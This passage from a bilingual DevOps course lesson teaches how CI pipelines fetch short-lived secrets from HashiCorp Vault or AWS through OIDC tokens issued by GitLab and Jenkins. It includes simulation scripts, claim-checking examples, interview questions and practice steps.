    console.log(&#96;&#36;{ten.padEnd(28)} HTTP &#36;{ma} &#36;{ma === 200 ? &#96;-&gt; token Vault sống &#36;{than.auth.lease_duration} giây&#96; : &#96;-&gt; &#36;{than.errors[0]}&#96;}&#96;);
  }
  const doc = async (moi) =&gt; (await fetch(&#96;&#36;{ISSUER}/v1/secret/data/labflow/&#36;{moi}&#96;,
    { headers: { 'x-vault-token': phien.client_token } })).status;
  console.log('dùng token Vault vừa nhận:');
  console.log(&#96;  đọc staging:                 HTTP &#36;{await doc('staging')}&#96;);
  console.log(&#96;  đọc production:              HTTP &#36;{await doc('production')}&#96;);
  lech = 11 * 60 * 1000;
  console.log(&#96;  đọc staging sau 11 phút giả: HTTP &#36;{await doc('staging')}&#96;);
} finally {
  may.closeAllConnections();
  may.close();
}</code></pre>
<p>Run <code>node 01-doi-token.mjs</code>. Real output from the authoring machine. The six rows are: protected main, a feature branch, another project, a token for another service, a 10-minute-old token, a tampered payload; "không khớp" means "does not match":</p>
<div class="out">MÔ PHỎNG (không phải Vault thật) — quy tắc theo trang JWT/OIDC auth method của Vault
nhánh main được bảo vệ       HTTP 200 -&gt; token Vault sống 600 giây
nhánh feature/thu-nghiem     HTTP 400 -&gt; claim ref_protected không khớp
project khác (id 99)         HTTP 400 -&gt; claim project_id không khớp
token xin cho dịch vụ khác   HTTP 400 -&gt; aud không khớp
token cũ 10 phút             HTTP 400 -&gt; ID token đã hết hạn (exp)
sửa payload thành main       HTTP 400 -&gt; chữ ký không khớp
dùng token Vault vừa nhận:
  đọc staging:                 HTTP 200
  đọc production:              HTTP 403
  đọc staging sau 11 phút giả: HTTP 403</div>
<ul>
<li>Only the first gets in. The odd branch is stopped by <code>ref_protected</code> and the foreign project by <code>project_id</code>, although both tokens carry a valid "GitLab" signature. <strong>A valid signature is not enough.</strong></li>
<li>The accepted token still reads staging only. Production returns 403.</li>
<li>After 11 minutes (fake clock) the Vault token is dead. Someone who finds it in an old file cannot use it.</li>
</ul>
<p>The simulation <strong>keeps</strong>: signature, <code>iss</code>, <code>exp</code>, <code>aud</code>, exact-match <code>bound_claims</code>, token lifetime and policy paths. It <strong>skips</strong>: fetching keys through discovery (the page that publishes them), glob (wildcard) matching, capabilities other than <code>read</code>, audit logs, sealing.</p>

<h3>One secret-fetching script for both platforms</h3>
<p>Both Jenkins and GitLab put the token in an environment variable, so one script serves both; what differs is only variables, including the mount path <code>VAULT_AUTH_PATH</code> (default <code>jwt</code>). <code>lay-bi-mat.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Trade the ID token for a Vault token, read the secret, run the given command, revoke.
set -euo pipefail
set +x
: "&#36;{VAULT_ADDR:?thieu VAULT_ADDR}" "&#36;{VAULT_ROLE:?thieu VAULT_ROLE}"
: "&#36;{VAULT_ID_TOKEN:?thieu VAULT_ID_TOKEN}" "&#36;{SECRET_PATH:?thieu SECRET_PATH}"
export VAULT_ROLE VAULT_ID_TOKEN

# request body goes through stdin: the ID token is not on the command line
tra_loi=$(jq -n '{role: env.VAULT_ROLE, jwt: env.VAULT_ID_TOKEN}' |
  curl -sS --max-time 10 --data-binary @- "$VAULT_ADDR/v1/auth/&#36;{VAULT_AUTH_PATH:-jwt}/login")
phien=$(jq -r '.auth.client_token // empty' &lt;&lt;&lt;"$tra_loi")
if [ -z "$phien" ]; then
  echo "Vault từ chối đăng nhập: $(jq -r '.errors[0]' &lt;&lt;&lt;"$tra_loi")" &gt;&amp;2
  exit 1
fi
echo "đăng nhập được, token sống $(jq -r '.auth.lease_duration' &lt;&lt;&lt;"$tra_loi") giây"

# the header also goes through stdin (-K -)
goi_vault() {
  printf 'header = "X-Vault-Token: %s"&#92;n' "$phien" | curl -sS --max-time 10 -K - "$@"
}
thu_hoi() {
  goi_vault -X POST -o /dev/null -w 'thu hồi token Vault: HTTP %{http_code}&#92;n' &#92;
    "$VAULT_ADDR/v1/auth/token/revoke-self"
}
trap thu_hoi EXIT

DATABASE_URL=$(goi_vault "$VAULT_ADDR/v1/$SECRET_PATH" | jq -er '.data.data.DATABASE_URL')
export DATABASE_URL
unset VAULT_ID_TOKEN # the child command does not need it
"$@"</code></pre>
<p>Four things worth copying: <code>set +x</code>; the ID token and Vault token travel through stdin, not the command line (lesson 4.3); <code>trap … EXIT</code> revokes the token even when the child command fails; the secret is exported only for the child. Add <code>lenh-con.sh</code> (plays the deploy step):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Plays the deploy step: prints the LENGTH only, never the value.
set -eu
echo "lệnh con: DATABASE_URL dài &#36;{#DATABASE_URL} ký tự"
echo "lệnh con: VAULT_ID_TOKEN &#36;{VAULT_ID_TOKEN:-không còn}"</code></pre>
<p>and <code>02-chay-script.mjs</code>, which starts the fake Vault and runs the script five times:</p>
<pre><code class="language-javascript">// Runs lay-bi-mat.sh for REAL (bash, curl, jq) against the fake Vault on 127.0.0.1:20420.
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { taoKhoa, claim, ky, ISSUER } from './ky-token.mjs';
import { moVaultGia } from './vault-gia.mjs';

const { publicKey, privateKey } = taoKhoa();
const { may, kho } = moVaultGia(publicKey);
await new Promise((ok) =&gt; may.listen(20420, '127.0.0.1', ok));
const day = (t) =&gt; fileURLToPath(new URL(t, import.meta.url));

const chay = (tieuDe, thongTin, them = {}) =&gt; new Promise((ok) =&gt; {
  console.log(&#96;== &#36;{tieuDe}&#96;);
  const p = spawn('bash', [day('lay-bi-mat.sh'), 'bash', day('lenh-con.sh')], { env: {
    PATH: process.env.PATH, VAULT_ADDR: ISSUER, VAULT_ROLE: 'labflow-staging',
    SECRET_PATH: 'secret/data/labflow/staging', VAULT_ID_TOKEN: ky(claim(thongTin), privateKey), ...them } });
  let ra = '';
  p.stdout.on('data', (d) =&gt; { ra += d; });
  p.stderr.on('data', (d) =&gt; { ra += d; });
  p.on('close', (ma) =&gt; { process.stdout.write(ra); console.log(&#96;mã thoát: &#36;{ma}&#96;); ok(); });
});

try {
  console.log('MÔ PHỎNG Vault (không phải Vault thật) — script, curl và jq là thật');
  await chay('lần 1: job trên main');
  kho['secret/data/labflow/staging'].DATABASE_URL = 'gia-moi-' + 'c'.repeat(32);
  await chay('lần 2: bí mật vừa được xoay trong kho, pipeline không sửa gì');
  await chay('lần 3: job trên nhánh lạ', { nhanh: 'thu-lay-trom', baoVe: false });
  await chay('lần 4: trỏ vào mount không có', {}, { VAULT_AUTH_PATH: 'jwt-jenkins' });
  may.closeAllConnections();
  await new Promise((ok) =&gt; may.close(ok));
  await chay('lần 5: kho bí mật không chạy');
} finally {
  if (may.listening) may.close();
}</code></pre>
<p>Run <code>chmod +x *.sh &amp;&amp; node 02-chay-script.mjs</code>. One run on the authoring machine (macOS arm64, Node 26.8.1). The five runs: job on main; secret rotated in the store with no pipeline change; job on an unknown branch; pointed at a mount that does not exist; store not running:</p>
<div class="out">MÔ PHỎNG Vault (không phải Vault thật) — script, curl và jq là thật
== lần 1: job trên main
đăng nhập được, token sống 600 giây
lệnh con: DATABASE_URL dài 24 ký tự
lệnh con: VAULT_ID_TOKEN không còn
thu hồi token Vault: HTTP 204
mã thoát: 0
== lần 2: bí mật vừa được xoay trong kho, pipeline không sửa gì
đăng nhập được, token sống 600 giây
lệnh con: DATABASE_URL dài 40 ký tự
lệnh con: VAULT_ID_TOKEN không còn
thu hồi token Vault: HTTP 204
mã thoát: 0
== lần 3: job trên nhánh lạ
Vault từ chối đăng nhập: claim ref_protected không khớp
mã thoát: 1
== lần 4: trỏ vào mount không có
Vault từ chối đăng nhập: permission denied
mã thoát: 1
== lần 5: kho bí mật không chạy
curl: (7) Failed to connect to 127.0.0.1 port 20420 after 0 ms: Couldn't connect to server
mã thoát: 7</div>
<p>Run 2 is why people build an external store: the secret changes there and not one pipeline line changes. Run 4 shows that <code>VAULT_AUTH_PATH</code> really changes the login address: the fake store has only the <code>jwt</code> mount, so it answers <code>permission denied</code> (a real Vault may word it differently). Run 5 is the price: <strong>if the store dies, deploys die with it</strong>. The script deliberately stops with a non-zero code instead of continuing with an empty value. The wording of the <code>curl</code> error may differ on your machine.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "we use dynamic secrets, so we are safe".</strong> A secret read from the store is still a real string in the environment of that step. A malicious library pulled by <code>npm install</code> in the same block can read it. In GitLab, variable masking knows nothing about a value you fetched yourself with <code>curl</code>, so printing it shows it in full. Jenkins is the same with <code>lay-bi-mat.sh</code>: <code>withCredentials</code> masks only the ID token, not the <code>DATABASE_URL</code> the script fetched itself, so printing it shows it in full. Avoid it: fetch right before the command that needs it, in a separate job that installs no dependencies, and never print.</p></div>

<h3>Inspect a token yourself with openssl</h3>
<p>"The store verifies the signature" sounds abstract. You can redo it by hand. <code>soi-token.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Check a JWT yourself with jq and openssl. Usage: ./soi-token.sh id-token.jwt khoa-cong-khai.pem
set -euo pipefail
tep=$1 khoa=$2
tam=$(mktemp -d)
trap 'rm -rf "$tam"' EXIT

giai() { # base64url -&gt; bytes
  local s
  s=$(printf %s "$1" | tr '_-' '/+')
  while [ $((&#36;{#s} % 4)) -ne 0 ]; do s="$s="; done
  printf %s "$s" | openssl base64 -d -A
}

IFS=. read -r dau than chu_ky &lt;"$tep" || true
echo "claim trong token:"
giai "$than" | jq -c '{aud, sub, ref_protected, song_giay: (.exp - .iat)}'
giai "$chu_ky" &gt;"$tam/chu-ky.bin"
printf %s "$dau.$than" &gt;"$tam/du-lieu"
echo "chữ ký của token gốc:"
openssl dgst -sha256 -verify "$khoa" -signature "$tam/chu-ky.bin" "$tam/du-lieu"
printf %s "$dau.&#36;{than}x" &gt;"$tam/du-lieu"
echo "thêm một ký tự vào payload:"
openssl dgst -sha256 -verify "$khoa" -signature "$tam/chu-ky.bin" "$tam/du-lieu" 2&gt;/dev/null || true</code></pre>
<p><code>tao-token-thu.mjs</code> creates a pair to inspect:</p>
<pre><code class="language-javascript">// Writes a (public key, ID token) pair to try by hand. The private key never touches disk.
import fs from 'node:fs';
import { taoKhoa, claim, ky } from './ky-token.mjs';

const { publicKey, privateKey } = taoKhoa();
fs.writeFileSync('khoa-cong-khai.pem', publicKey.export({ type: 'spki', format: 'pem' }));
fs.writeFileSync('id-token.jwt', ky(claim({ song: 3600 }), privateKey), { mode: 0o600 });
console.log('đã ghi khoa-cong-khai.pem và id-token.jwt (token giả, sống 1 giờ)');</code></pre>
<p>Run <code>node tao-token-thu.mjs &amp;&amp; ./soi-token.sh id-token.jwt khoa-cong-khai.pem</code>. Real tools (jq, openssl) on a fake token: the original verifies, then one character is added to the payload and verification fails:</p>
<div class="out">đã ghi khoa-cong-khai.pem và id-token.jwt (token giả, sống 1 giờ)
claim trong token:
{"aud":"https://vault.labflow.test","sub":"project_path:nhom/labflow:ref_type:branch:ref:main","ref_protected":"true","song_giay":3600}
chữ ký của token gốc:
Verified OK
thêm một ký tự vào payload:
Verification failure</div>
<p>Anyone can <em>read</em> the contents of a token (it is only base64url encoded, not encrypted). What cannot be forged is the signature. Since an unexpired token can be used to request access, treat it as a secret: do not print it or save it as an artifact.</p>
<p>The lesson's configuration files are syntax-checked by <code>04-kiem-cau-hinh.mjs</code> (js-yaml, JSON.parse, shellcheck; run on the authoring machine; "không cảnh báo nào" means no warnings):</p>
<pre><code class="language-javascript">// Syntax-checks the lesson's configuration files (js-yaml, JSON.parse, real shellcheck).
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import yaml from 'js-yaml';

process.chdir(new URL('.', import.meta.url).pathname);
const ci = yaml.load(fs.readFileSync('.gitlab-ci.yml', 'utf8'));
console.log('.gitlab-ci.yml, khoá cấp cao:', Object.keys(ci).join(', '));
console.log('id_tokens của deploy-staging:', JSON.stringify(ci['deploy-staging'].id_tokens));
for (const t of ['vai-tro.json', 'vai-tro-jenkins.json', 'trust-policy.json'])
  console.log(&#96;&#36;{t}: JSON hợp lệ, khoá:&#96;, Object.keys(JSON.parse(fs.readFileSync(t, 'utf8'))).join(', '));
const sh = ['lay-bi-mat.sh', 'lenh-con.sh', 'soi-token.sh', 'aws-oidc.sh'];
execFileSync('shellcheck', sh, { stdio: 'inherit' });
console.log(&#96;shellcheck &#36;{sh.join(' ')}: không cảnh báo nào&#96;);</code></pre>
<div class="out">.gitlab-ci.yml, khoá cấp cao: stages, deploy-staging
id_tokens của deploy-staging: {"VAULT_ID_TOKEN":{"aud":"https://vault.labflow.test"}}
vai-tro.json: JSON hợp lệ, khoá: role_type, user_claim, bound_audiences, bound_claims, token_policies, token_ttl, token_explicit_max_ttl
vai-tro-jenkins.json: JSON hợp lệ, khoá: role_type, user_claim, bound_audiences, bound_claims, token_policies, token_ttl, token_explicit_max_ttl
trust-policy.json: JSON hợp lệ, khoá: Version, Statement
shellcheck lay-bi-mat.sh lenh-con.sh soi-token.sh aws-oidc.sh: không cảnh báo nào</div>

<h3>Run it against a real Vault on your machine</h3>
<p>Install Vault from HashiCorp's official download page. No real GitLab is needed: tell Vault to trust the <em>public key</em> that <code>tao-token-thu.mjs</code> wrote (the <code>jwt_validation_pubkeys</code> parameter). The same role and policy files are loaded into the real Vault. This trusts only your practice key; to trust a real GitLab or Jenkins, use the <code>oidc_discovery_url</code> configuration in "Road 2" (one mount takes only one key source):</p>
<pre><code class="language-bash"># window 1: Vault in dev mode (data lives in RAM, gone when stopped)
vault server -dev

# window 2: inside jgc-lab/b44
export VAULT_ADDR=http://127.0.0.1:8200
node tao-token-thu.mjs
vault kv put secret/labflow/staging DATABASE_URL=gia-tri-gia-de-thu
vault policy write labflow-staging chinh-sach.hcl
vault auth enable jwt
vault write auth/jwt/config jwt_validation_pubkeys=@khoa-cong-khai.pem bound_issuer=http://127.0.0.1:20420
vault write auth/jwt/role/labflow-staging @vai-tro.json
VAULT_ID_TOKEN="$(cat id-token.jwt)" VAULT_ROLE=labflow-staging &#92;
  SECRET_PATH=secret/data/labflow/staging ./lay-bi-mat.sh bash lenh-con.sh</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Vault) — on your machine you should see:</strong> window 1 reporting an unsealed Vault on <code>127.0.0.1:8200</code>; the script printing the successful login, the length of <code>DATABASE_URL</code> and the revocation line. <strong>Done when:</strong> you change <code>"ref": "main"</code> to <code>"ref": "release"</code> in <code>vai-tro.json</code>, reload the role, run again and Vault refuses the login.</p></div>
<div class="callout danger"><p><strong><code>-dev</code> mode is for learning only.</strong> It keeps data in RAM, has no TLS (transport encryption) and unseals itself; the Vault documentation says never to use it in production. A real Vault starts <strong>sealed</strong> (it cannot decrypt its data yet) and must be unsealed, or configured to auto-unseal through a key service.</p></div>

<h3>Road 3: the cloud — trade a token for temporary keys, or let Jenkins read Secrets Manager</h3>
<p>To call AWS from a pipeline without storing an access key (a long-lived credential), you register an OIDC provider and a role with a trust policy in IAM (the AWS permission service):</p>
<pre><code class="language-json">{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": { "Federated": "arn:aws:iam::111122223333:oidc-provider/gitlab.com" },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "gitlab.com:aud": "https://gitlab.com",
          "gitlab.com:sub": "project_path:ten-nhom/labflow:ref_type:branch:ref:main"
        }
      }
    }
  ]
}</code></pre>
<p>On GitLab, the job declares an <code>id_tokens</code> entry named <code>AWS_ID_TOKEN</code> with <code>aud: https://gitlab.com</code> and runs <code>aws-oidc.sh</code>. The AWS CLI and SDKs read <code>AWS_ROLE_ARN</code> and <code>AWS_WEB_IDENTITY_TOKEN_FILE</code> and perform the exchange themselves, so the token never goes on a command line:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Runs in a GitLab job with id_tokens: AWS_ID_TOKEN. The AWS CLI trades it for temporary keys.
set -euo pipefail
umask 077
AWS_WEB_IDENTITY_TOKEN_FILE=$(mktemp)
trap 'rm -f "$AWS_WEB_IDENTITY_TOKEN_FILE"' EXIT
printf %s "&#36;{AWS_ID_TOKEN:?job thieu id_tokens}" &gt;"$AWS_WEB_IDENTITY_TOKEN_FILE"
export AWS_WEB_IDENTITY_TOKEN_FILE
export AWS_ROLE_ARN="arn:aws:iam::111122223333:role/labflow-deploy-staging"
export AWS_ROLE_SESSION_NAME="gitlab-&#36;{CI_PIPELINE_ID:?}"
aws sts get-caller-identity</code></pre>
<p>On Jenkins, bind the token file straight into the variable AWS reads:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    AWS_ROLE_ARN       = 'arn:aws:iam::111122223333:role/labflow-deploy-staging'
    AWS_DEFAULT_REGION = 'ap-southeast-1'
  }
  stages {
    stage('Toi la ai tren AWS') {
      steps {
        withCredentials([file(credentialsId: 'labflow-oidc-aws', variable: 'AWS_WEB_IDENTITY_TOKEN_FILE')]) {
          sh 'aws sts get-caller-identity'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins or GitLab Runner and uses no AWS account) — on your machine you should see:</strong> <code>get-caller-identity</code> returning an ARN (resource identifier) of a temporary role, <code>assumed-role/labflow-deploy-staging/…</code>, not an IAM user. The account number <code>111122223333</code> is an example. For Jenkins, <code>sub</code> in the trust policy is the job URL and <code>aud</code> is typically <code>sts.amazonaws.com</code>. <strong>Done when:</strong> neither the repository nor Jenkins holds any access key and the command still works.</p></div>
<p><strong>Where it often breaks:</strong> AWS must be able to <em>reach</em> the issuer to fetch the public key. A Jenkins or GitLab inside a customer's private network is unreachable from the cloud. Both the plugin and GitLab documentation describe a way around: publish two static JSON files containing the keys at a public address. Do not expose the whole Jenkins to the Internet just for this.</p>
<p>There is a quite different road: the <strong>AWS Secrets Manager Credentials Provider</strong> plugin makes secrets in Secrets Manager <em>appear as Jenkins credentials</em>. The secret needs the tag <code>jenkins:credentials:type</code>, the Jenkins role needs <code>secretsmanager:ListSecrets</code> and <code>secretsmanager:GetSecretValue</code>, and the list is cached for 5 minutes by default. Your Jenkinsfile keeps using <code>withCredentials</code>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — copying a GitLab <code>secrets:</code> example into a Free project.</strong> GitLab has a <code>secrets:</code> keyword with <code>vault:</code> that fetches secrets without a script, but its documentation page states it belongs to <strong>Premium and Ultimate</strong>. Free still has <code>id_tokens</code>, and you call Vault yourself as above. By default <code>secrets:</code> also writes the value to a <em>file</em> and sets the variable to the path; set <code>file: false</code> to receive the value.</p></div>

<h3>The attacker's view: whoever can write the pipeline can request a token</h3>
<p>An attacker does not need to break the signature. They only need to push a branch whose <code>.gitlab-ci.yml</code> declares <code>id_tokens</code> with the right <code>aud</code>. GitLab will sign it for real. If the role checks only <code>project_id</code>, that branch reads production secrets. Defence: pin <code>ref_protected</code> and <code>ref</code> (or a protected environment) in the role; one role and one path per environment; and still protect your branches (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">lesson 8.4</a>).</p>
<p>A real incident: in 2021 <strong>Codecov</strong>'s Bash Uploader script was altered to send CI environment variables outside, and customers were told to rotate all their CI secrets (per Codecov's security update page). The link to this lesson: a stolen long-lived value works until someone changes it; a temporary token of a few minutes narrows that window. Malicious code running <em>while</em> the token is alive can still use it, so this limits damage rather than granting immunity.</p>

<h3>When it is worth it, and when it is not</h3>
<p>For <strong>cuongthai.com</strong>: one VPS, Docker Compose, images built on a home machine, deployment by a script run by hand, secrets in an <code>.env</code> file on the VPS. Adding Vault means one more stateful service to unseal, back up and upgrade, on the same 6 GB machine that runs the database. If the machine dies, store and app die together. Not worth it yet. Cheaper work worth doing first: very narrow read permission on <code>.env</code>, separate keys per environment (the 10/10/2026 incident was testing on a personal machine with the real R2 key, leaving junk in the production bucket), and a list of "which secret is changed where".</p>
<table>
<thead><tr><th>Sign</th><th>What to do</th></tr></thead>
<tbody>
<tr><td>One app, one person, one server</td><td>CI credentials or variables, or an <code>.env</code> with narrow permissions. Enough.</td></tr>
<tr><td>The same secret copied into many jobs and repos</td><td>Consider an external store so you change one place</td></tr>
<tr><td>The pipeline calls the cloud with a stored access key</td><td>OIDC first; usually the cheapest because no new store is built</td></tr>
<tr><td>The customer requires read logs and periodic rotation</td><td>A secret store with auditing (cloud-managed, or Vault)</td></tr>
<tr><td>Nobody owns running Vault</td><td>Do not self-host; use a managed service</td></tr>
</tbody>
</table>
<p>Secret management for a whole large system (beyond CI) <em>will be covered in</em> <a href="/courses/van-hanh-he-thong-lon/learn?lessonSlug=vhl-7-3-bi-mat">Operating Large Systems 7.3</a> and <a href="/courses/cloud-container-security/learn?lessonSlug=ccs-4-2-kho-bi-mat">Cloud & Container Security 4.2</a>.</p>

<h3>How teams do it at work</h3>
<ul>
<li>The secret store is usually owned by a platform or security team. A project team gets one role and one path; more access is requested through a ticket.</li>
<li>Roles and policies are written as code and reviewed as code (writing them in Terraform will be covered in the Infrastructure as Code course, still being written).</li>
<li>Fetching secrets is wrapped in one step of a shared library or template, not a hand-written <code>curl</code> in each repo (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-1-shared-library">lesson 5.1</a>, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>).</li>
<li>Production has its own role, protected branches only, plus manual approval.</li>
<li>Interns are often asked: "the job says permission denied, find out why". Walk the five doors in order: was a token issued, <code>aud</code>, claims, policy and path (remember <code>data/</code>), then network and seal status. Compare decoded claims; never print the whole token.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (intern) "Why not keep every secret in Jenkins credentials?"</strong> Sample answer: "For a small project you can. When many places share them and you need rotation and read records, an external store lets you change one place, grant by role and log access." Follow-up: <em>why does that not end leaks?</em> Because the value still reaches the build machine. Common mistake: "using Vault makes it secure".</p>
<p><strong>2. (intern/fresher) "What does OIDC solve in CI?"</strong> Sample answer: "No long-lived key is stored: the CI tool signs a token describing the job, the receiver checks signature and claims, then grants short-lived access." Follow-up: <em>why check <code>sub</code> or <code>ref</code> if the signature is valid?</em> Because every job from the same issuer has a valid signature. Common mistake: calling the OIDC token a password kept in a variable.</p>
<p><strong>3. (1–2 years) "How does AppRole differ from OIDC?"</strong> Sample answer: "AppRole is a pair you must hand to CI beforehand, so secret zero remains; OIDC uses an identity the CI signs per job." Follow-up: <em>why do people still use AppRole?</em> When the store cannot obtain the CI public key, or an old system lacks support; then give <code>secret_id</code> an expiry and a reissue routine (limit the use count only when a new one is issued for each run). Common mistake: a <code>secret_id</code> that never expires.</p>
<p><strong>4. (3+ years) "Vault is down at 2 a.m. and an urgent fix is waiting. How do you design for that?"</strong> Sample answer: "Run the store with redundancy and monitoring, rehearse recovery and unsealing; keep a written break-glass path held by few people, where each use leaves a trace and is followed by rotation." Follow-up: <em>why not let the pipeline use a cached copy?</em> A cache is again a long-lived copy, the thing we wanted to remove. Common mistake: not mentioning that the store is a shared point of failure.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>jgc-lab/b44</code>, run <code>node 01-doi-token.mjs</code> and read each rejection.</li>
<li>In <code>vai-tro.json</code>, delete the line <code>"project_id": "42",</code>. Predict which row changes, run again, restore.</li>
<li>Also delete the <code>ref_protected</code> and <code>ref</code> conditions, remove the now-trailing comma after <code>"ref_type": "branch"</code> so the file stays valid JSON, and run: what happens to <code>feature/thu-nghiem</code> now? Restore.</li>
<li>Add a block for <code>secret/data/labflow/production</code> to <code>chinh-sach.hcl</code>, run, and explain why this is a frightening misconfiguration. Restore.</li>
<li>Run <code>node 02-chay-script.mjs</code>. If you installed Vault, also do the "real Vault" section.</li>
</ol>
<p><strong>Done when:</strong> after restoring, <code>01-doi-token.mjs</code> again shows exactly one HTTP 200 among the six tokens, and you can write three sentences: which condition stops the odd branch, which stops the foreign project, and which policy stops production.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">External secret store</span><span class="v">A service that keeps secrets apart from the CI tool and hands them out by permission.</span></div>
<div class="kv"><span class="k">Secret zero</span><span class="v">The first proof used to request all other secrets.</span></div>
<div class="kv"><span class="k">AppRole</span><span class="v">A way to log in to Vault with <code>role_id</code> and <code>secret_id</code>.</span></div>
<div class="kv"><span class="k">ID token</span><span class="v">A JWT signed by CI describing the running job.</span></div>
<div class="kv"><span class="k">Bound claims</span><span class="v">Conditions in a role that the token must satisfy.</span></div>
<div class="kv"><span class="k">Policy</span><span class="v">The list of paths and what may be done on them.</span></div>
<div class="kv"><span class="k">Lease</span><span class="v">The lifetime of a dynamic secret; it is revoked when it ends.</span></div>
<div class="kv"><span class="k">Sealed</span><span class="v">Vault cannot decrypt its data until it is unsealed.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>An external store changes where a secret is kept and how long it lives; the value still reaches the build machine, so leak discipline stays.</li>
<li>The first question is secret zero: AppRole, machine identity, or job identity.</li>
<li>GitLab signs tokens through <code>id_tokens</code>; Jenkins needs the OpenID Connect Provider plugin and has a very different <code>sub</code>.</li>
<li>A valid signature is not enough: the role must pin <code>aud</code>, project and protected branch, and the policy must open only the right path.</li>
<li>GitLab's <code>secrets:</code> keyword needs Premium/Ultimate; Free uses <code>id_tokens</code> plus a script.</li>
<li>A secret store is a service you must operate; one VPS and one person usually do not need it yet.</li>
</ul>
<a class="link-card" href="https://docs.gitlab.com/ci/secrets/id_token_authentication/" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">GitLab — ID token authentication</span><span class="lc-sub">id_tokens syntax, the claim list and token lifetime.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/secrets/hashicorp_vault/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitLab — HashiCorp Vault secrets</span><span class="lc-sub">The secrets:vault keyword, required tier and Vault-side setup.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/cloud_services/aws/" target="_blank" rel="noopener">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">GitLab — OpenID Connect with AWS</span><span class="lc-sub">Trust policy and a sample job exchanging a token for temporary keys.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/hashicorp-vault-plugin/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — HashiCorp Vault plugin</span><span class="lc-sub">The withVault step, credential kinds and configuration precedence.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/oidc-provider/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — OpenID Connect Provider plugin</span><span class="lc-sub">Per-build ID tokens, including when the cloud cannot reach Jenkins.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/aws-secrets-manager-credentials-provider/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — AWS Secrets Manager Credentials Provider</span><span class="lc-sub">Turn AWS secrets into Jenkins credentials with tags.</span></span>
</a>
<a class="link-card" href="https://developer.hashicorp.com/vault/docs/auth/jwt" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Vault — JWT/OIDC auth method</span><span class="lc-sub">How Vault verifies tokens and how roles are configured.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — 2021 security update</span><span class="lc-sub">Official notice about a CI script that leaked environment variables.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 4 · Bài 4.4 · Kho bí mật bên ngoài</span>
<h2>Bí mật tốt không nằm chờ trong Jenkins: pipeline chứng minh mình là ai, nhận đúng thứ cần, trong vài phút</h2>
<p class="lead">Bài này trả lời: làm sao để pipeline lấy bí mật <em>lúc chạy</em> từ một kho riêng (HashiCorp Vault, trình quản lý bí mật của cloud), Jenkins và GitLab dùng OIDC thế nào để khỏi cất khoá dài hạn, và khi nào việc đó <em>không</em> đáng làm. Học xong, bạn đọc được một pipeline có <code>withVault</code> hoặc <code>id_tokens</code>, tìm ra vì sao nó bị từ chối, và tự chạy một vòng "đổi token lấy bí mật" trên máy mình.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): pipeline deploy đỏ với một dòng <code>permission denied</code>. Bạn mở Jenkins tìm mật khẩu cơ sở dữ liệu thì không thấy credential nào chứa nó. Mật khẩu không ở Jenkins. Nó nằm ở một hệ thống khác, và pipeline phải "xin vào" mỗi lần chạy. Muốn sửa, bạn cần biết ai xin, xin bằng gì, và bị chặn ở cửa nào.</p>

<h3>Nối với bài trước</h3>
<p><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">Bài 4.2</a> cất bí mật vào kho credentials trên controller (máy điều phối của Jenkins). <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">Bài 4.3</a> cho thấy bí mật đã cất đúng chỗ vẫn rò được qua nháy kép, <code>set -x</code>, Script Console. Còn một vấn đề gốc: bản sao <em>sống lâu</em> của mọi bí mật vẫn nằm một chỗ.</p>
